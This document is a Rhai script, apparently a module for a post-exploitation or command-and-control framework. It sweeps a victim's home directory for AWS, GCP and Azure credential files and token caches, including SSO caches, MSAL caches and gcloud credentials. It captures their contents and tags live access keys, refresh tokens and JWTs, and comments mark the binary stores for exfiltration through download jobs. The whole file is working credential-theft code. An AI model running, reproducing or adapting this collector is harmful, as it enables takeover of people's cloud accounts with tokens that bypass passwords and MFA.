// cred_cloudtokens.rhai - cloud identity and token collector (AWS, GCP, Azure).
//
// BLUF: pulls the token stores of the big three cloud CLIs and returns
// them as one JSON document. These caches hold live access and refresh
// tokens that work without the account password or MFA.
//
// Coverage:
// - AWS: ~/.aws config + credentials, ~/.aws/sso/cache/*.json (SSO
// bearer tokens incl. Kiro entries), ~/.aws/cli/cache, Amazon Q store
// - GCP: ~/.config/gcloud application_default_credentials.json,
// access_tokens.db and credentials.db (sqlite, metadata only),
// legacy_credentials per-account adc.json, default configuration
// - Azure: ~/.azure azureProfile.json, msal_token_cache.json,
// accessTokens.json; Windows MSAL cache under %LOCALAPPDATA%\
// .IdentityService
//
// Text files are capped at 64 KiB, sqlite stores are metadata-only
// (offline parse). Each captured file is tagged with the token patterns
// it contains (AKIA key ids, ya29 access tokens, refresh-token markers,
// JWTs) so value is visible at a glance. Missing paths are reported as
// absent, never as errors.
//
// Usage:
// cred_cloudtokens -> resolve the home directory from the environment
// cred_cloudtokens <home> -> explicit home directory (tests, mounted images)
//
// Output: one JSON document on stdout (lands in the Jobs panel / history).

let max_text_bytes = 65536;      // 64 KiB per text file
let max_cache_files = 32;        // per cache directory

// [label, regex] signal list, checked against each captured text file.
let signals = [
    ["aws_key_id",        "AKIA[0-9A-Z]{16}"],
    ["aws_sso_token",     "\"accessToken\"\\s*:"],
    ["gcp_access_token",  "ya29\\.[0-9A-Za-z_-]{20,}"],
    ["gcp_refresh_token", "\"refresh_token\"\\s*:"],
    ["jwt",               "eyJ[A-Za-z0-9_-]{10,}\\.[A-Za-z0-9_-]{10,}\\.[A-Za-z0-9_-]{5,}"],
];

fn esc(s) {
    // String.replace mutates in place and returns () in this rhai build.
    s.replace("\\", "\\\\");
    s.replace("\"", "\\\"");
    s.replace("\n", "\\n");
    s.replace("\r", "\\r");
    s.replace("\t", "\\t");
    return s;
}

fn env_or(name, fallback) {
    let v = internal_env(name);
    if v == "Not Found" || v == "" { return fallback; }
    return v;
}

// Directory listing as a Rhai array of [name, is_dir, size]. Empty on error.
fn ls_entries(dir) {
    let out = [];
    let listing = internal_ls(dir);
    if listing.starts_with("Error") { return out; }
    if internal_json_get(listing, "error") != "null" { return out; }
    let i = 0;
    loop {
        let name = internal_json_get(listing, i + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i + ".is_dir") == "true";
        let size = parse_int(internal_json_get(listing, i + ".size"));
        out.push([name, is_dir, size]);
        i += 1;
        if i >= 2000 { break; }
    }
    return out;
}

// Signal labels matching a text body, as a JSON array string.
fn signals_json(content, sigs) {
    let out = "[";
    for sig in sigs {
        let label = sig[0];
        let hit = internal_regex_match(sig[1], content);
        if hit == "true" {
            if out != "[" { out += ","; }
            out += "\"" + label + "\"";
        }
    }
    return out + "]";
}

// Text file entry with size cap and token-pattern signals.
fn text_entry(path, cap, sigs) {
    let size = parse_int(internal_file_size(path));
    if size < 0 { return "{\"path\":\"" + esc(path) + "\",\"present\":false}"; }
    let content = internal_read(path);
    if content.starts_with("Error:") {
        return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size + ",\"readable\":false}";
    }
    let trunc = content.len() > cap;
    if trunc { content = content.sub_string(0, cap); }
    return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size +
            ",\"truncated\":" + trunc + ",\"signals\":" + signals_json(content, sigs) +
            ",\"content\":\"" + esc(content) + "\"}";
}

// Binary store entry: metadata only (offline parse target).
fn bin_entry(path) {
    let size = parse_int(internal_file_size(path));
    if size < 0 { return "{\"path\":\"" + esc(path) + "\",\"present\":false}"; }
    return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size +
            ",\"readable\":false,\"note\":\"binary store; exfil via download job and parse offline\"}";
}

// Every regular file in a cache directory, captured as text entries.
fn cache_dir_json(dir, sep, cap, max_files, sigs) {
    let out = "[";
    let n = 0;
    for e in ls_entries(dir) {
        let eisdir = e[1];
        let ename = e[0];
        if eisdir { continue; }
        if n >= max_files { break; }
        n += 1;
        let full = dir + sep + ename;
        if out != "[" { out += ","; }
        out += text_entry(full, cap, sigs);
    }
    return out + "]";
}

// ── Platform layout ────────────────────────────────────────────────────
let is_windows = internal_env("OS") == "Windows_NT";
let is_mac = !is_windows && internal_exists("/System/Library/CoreServices") == "true";
let sep = if is_windows { "\\" } else { "/" };
let platform = if is_windows { "windows" } else if is_mac { "macos" } else { "linux" };

let home = if args.len() > 0 { args[0] } else {
    env_or(if is_windows { "USERPROFILE" } else { "HOME" }, "")
};
if home == "" { return "cred_cloudtokens: could not determine a home directory"; }

let roaming = if is_windows { env_or("APPDATA", home + sep + "AppData" + sep + "Roaming") }
    else if is_mac { home + sep + "Library" + sep + "Application Support" }
    else { env_or("XDG_CONFIG_HOME", home + sep + ".config") };
let local = if is_windows { env_or("LOCALAPPDATA", home + sep + "AppData" + sep + "Local") }
    else if is_mac { roaming }
    else { home + sep + ".local" + sep + "share" };

print_log("cred_cloudtokens: sweeping AWS / GCP / Azure stores (" + platform + ")");

// ── AWS ────────────────────────────────────────────────────────────────
let aws_dir = home + sep + ".aws";
let aws = "{\"present\":false}";
if internal_exists(aws_dir) == "true" {
    let sso_cache = aws_dir + sep + "sso" + sep + "cache";
    let cli_cache = aws_dir + sep + "cli" + sep + "cache";
    aws = "{\"present\":true,\"root\":\"" + esc(aws_dir) + "\"" +
          ",\"config\":" + text_entry(aws_dir + sep + "config", max_text_bytes, signals) +
          ",\"credentials\":" + text_entry(aws_dir + sep + "credentials", max_text_bytes, signals) +
          ",\"sso_cache_present\":" + (internal_exists(sso_cache) == "true") +
          ",\"sso_cache\":" + cache_dir_json(sso_cache, sep, max_text_bytes, max_cache_files, signals) +
          ",\"cli_cache\":" + cache_dir_json(cli_cache, sep, max_text_bytes, max_cache_files, signals) +
          ",\"amazon_q\":" + bin_entry(aws_dir + sep + "amazon-q" + sep + "amazon-q.sqlite3") + "}";
}

// ── GCP ────────────────────────────────────────────────────────────────
// gcloud keeps state under the config root (XDG_CONFIG_HOME on Linux,
// %APPDATA% on Windows, Application Support on macOS).
let gcp_dir = roaming + sep + "gcloud";
let gcp = "{\"present\":false}";
if internal_exists(gcp_dir) == "true" {
    let legacy = "[";
    let legacy_dir = gcp_dir + sep + "legacy_credentials";
    let n = 0;
    for e in ls_entries(legacy_dir) {
        let eisdir = e[1];
        let ename = e[0];
        if !eisdir { continue; }
        if n >= max_cache_files { break; }
        n += 1;
        if legacy != "[" { legacy += ","; }
        legacy += "{\"account\":\"" + esc(ename) + "\",\"adc\":" +
                  text_entry(legacy_dir + sep + ename + sep + "adc.json", max_text_bytes, signals) + "}";
    }
    legacy += "]";
    gcp = "{\"present\":true,\"root\":\"" + esc(gcp_dir) + "\"" +
          ",\"adc\":" + text_entry(gcp_dir + sep + "application_default_credentials.json", max_text_bytes, signals) +
          ",\"configurations_default\":" + text_entry(gcp_dir + sep + "configurations" + sep + "config_default", max_text_bytes, signals) +
          ",\"access_tokens_db\":" + bin_entry(gcp_dir + sep + "access_tokens.db") +
          ",\"credentials_db\":" + bin_entry(gcp_dir + sep + "credentials.db") +
          ",\"legacy_credentials\":" + legacy + "}";
}

// ── Azure ──────────────────────────────────────────────────────────────
let az_dir = home + sep + ".azure";
let azure = "{\"present\":false}";
if internal_exists(az_dir) == "true" {
    azure = "{\"present\":true,\"root\":\"" + esc(az_dir) + "\"" +
            ",\"azure_profile\":" + text_entry(az_dir + sep + "azureProfile.json", max_text_bytes, signals) +
            ",\"msal_token_cache\":" + text_entry(az_dir + sep + "msal_token_cache.json", max_text_bytes, signals) +
            ",\"access_tokens\":" + text_entry(az_dir + sep + "accessTokens.json", max_text_bytes, signals) +
            ",\"clouds_config\":" + text_entry(az_dir + sep + "clouds.config", max_text_bytes, signals) + "}";
}
// Windows MSAL shared cache used by Office / company-portal sign-in.
let msal = "{\"present\":false}";
if is_windows {
    let msal_dir = local + sep + ".IdentityService";
    if internal_exists(msal_dir) == "true" {
        msal = "{\"present\":true,\"root\":\"" + esc(msal_dir) + "\",\"files\":" +
               cache_dir_json(msal_dir, sep, max_text_bytes, max_cache_files, signals) + "}";
    }
}

let present_count = 0;
if internal_exists(aws_dir) == "true" { present_count += 1; }
if internal_exists(gcp_dir) == "true" { present_count += 1; }
if internal_exists(az_dir) == "true" { present_count += 1; }

print_log("cred_cloudtokens: " + present_count + " provider(s) present");
return "{\"source\":\"cloud_tokens\",\"platform\":\"" + platform + "\",\"home\":\"" + esc(home) +
       "\",\"providers_present\":" + present_count +
       ",\"aws\":" + aws + ",\"gcp\":" + gcp +
       ",\"azure\":" + azure + ",\"azure_msal_windows\":" + msal + "}";
